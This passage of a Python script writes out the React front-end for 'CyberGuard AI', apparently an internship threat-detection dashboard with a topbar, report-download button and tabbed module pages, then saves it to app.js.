          <div className="clk-ver">Infosys Internship Edition</div>
        </div>
      </aside>

      {/* ── MAIN CONTENT ────────────────────── */}
      <div className="main-content">
        <header className="topbar">
          <div className="tb-title" style={{ display: 'flex', flexDirection: 'column' }}>
            <div style={{ display: 'flex', alignItems: 'center', gap: 6 }}>
              <span>{curNav?.label}</span>
              <span className="sep">/</span>
              <span className="sub" style={{ fontSize: 11, color: '#94a3b8' }}>{curNav?.desc}</span>
            </div>
            <div style={{ fontSize: 9.5, color: '#64748b', fontWeight: 500 }}>
              CyberGuard AI: Detect Threats · Analyze Risks · Secure Systems
            </div>
          </div>

          <div className="tb-actions">
            <div className="live-ind">SYSTEM SECURED</div>
            <button
              className="tbtn primary"
              onClick={() => setTab('module2')}
            >
              📂 Upload Log File
            </button>
            <button
              className="tbtn"
              onClick={() => window.open('/api/reports/export/pdf', '_blank')}
            >
              📄 Download PDF Report
            </button>
            <div style={{ display: 'flex', alignItems: 'center', gap: 6, padding: '4px 8px', background: 'var(--s2)', borderRadius: 5, border: '1px solid var(--b)', fontSize: 11 }}>
              <span>👤</span>
              <span style={{ fontWeight: 600 }}>SOC Intern Analyst</span>
            </div>
          </div>
        </header>

        <main className="page-cont">
          <div className="pg-hdr">
            <h1>
              {curNav?.label}
            </h1>
            <div style={{ display: 'flex', gap: 8, alignItems: 'center' }}>
              <span className="mod-tag">
                {tab === 'overview' ? 'Unified Overview' : `Internship ${curNav?.label.split(':')[0]}`}
              </span>
              <span className="live-ind">AI Engine Online</span>
            </div>
          </div>
          <div className="pg-sub">{curNav?.desc}</div>

          {tab === 'overview' && <OverviewPage onSwitchTab={setTab} />}
          {tab === 'module1' && <Module1ThreatIntelPage />}
          {tab === 'module2' && <Module2AIDetectionPage />}
          {tab === 'module3' && <Module3RiskPage />}
          {tab === 'module4' && <Module4ReportingPage />}

          <footer className="foot">
            CYBERGUARD AI &bull; Intelligent Threat Detection & Risk Monitoring Platform &bull; Infosys Internship Project
          </footer>
        </main>
      </div>
    </div>
  );
}

ReactDOM.createRoot(document.getElementById('root')).render(<App />);
'''

with open('app.js', 'w', encoding='utf-8') as f:
    f.write(app_code)

print(f"app.js rewritten cleanly! Total lines: {len(app_code.splitlines())}")
